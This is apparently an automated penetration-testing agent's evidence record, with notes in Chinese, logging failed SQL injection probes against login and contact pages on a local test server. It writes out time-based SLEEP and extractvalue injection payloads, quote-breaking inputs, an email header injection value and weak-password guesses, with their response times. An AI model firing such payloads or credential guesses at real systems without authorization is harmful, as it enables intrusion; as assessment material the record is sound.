# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"do_http_request POST /login.php (SLEEP/extractvalue payloads, concurrent=1) ; POST /contact.php (SLEEP payload) ; 8 weak-cred pairs","evidence_content":"主体: http://127.0.0.1:33085/login.php 与 /contact.php\n动作: 时间盲注/报错注入/引号破坏对照实验 (concurrent=1 顺序发送, 记录 duration_ms)\n观测:\n1) login.php 基线: username=admin\u0026password=x → 200, body 1135B, 4ms。\n2) 时间盲注 (均 200/1135B, 无延迟): username=admin' AND SLEEP(5)-- - → 5ms; ' OR SLEEP(5)-- - → 6ms; ' OR IF(1=1,SLEEP(5),0)-- - → 5ms; password=SLEEP(5) → 3ms; admin' AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- - → 4ms; admin\" AND SLEEP(5)-- - → 4ms。\n3) 报错注入: admin' AND extractvalue(1,concat(0x7e,version()))-- - → 200/1135B, 无 SQL 错误回显。\n4) 引号破坏 (反斜杠): username=admin\\\u0026password=x → 200/1135B; username=\\\u0026password= OR 1=1-- - → 200/1135B; username=admin\\\u0026password= OR SLEEP(5)-- - → 4ms; username=\\\u0026password= OR SLEEP(5)-- - → 16ms。均无 SQL 报错、无布尔/时间差异。\n5) contact.php: name=a\\\u0026email=a@b.com\u0026message= OR SLEEP(5)-- - → 200/782B, 8ms; 基线 name=a\u0026email=a@b.com\u0026message=plain → 200/782B, 3ms; 邮件头注入 email=a@b.com%0aBcc:%20x@y.com → 200/782B 与基线一致。\n6) 弱口令对照: 20 组 admin/administrator/root 常见密码 → 全部 200/1135B \"Incorrect username/password\"。\n控制含义: login.php 与 contact.php 均未观测到 SQL 注入可区分信号 (无时间差、无报错、无布尔差异); 反斜杠破坏引号也未触发 SQL 错误, 说明输入未进入可注入的 SQL 上下文或使用了参数化查询。据此排除这两个端点的 SQL 注入路径, 后续应转向其他攻击面。","evidence_id":"vuln.negative.sqli-login-contact","identifier":"save_sqli_negative","tool_call_id":"call_00_XVh0yySdlL5u7j8exCD10570","tool_name":"do_http_request"}
```

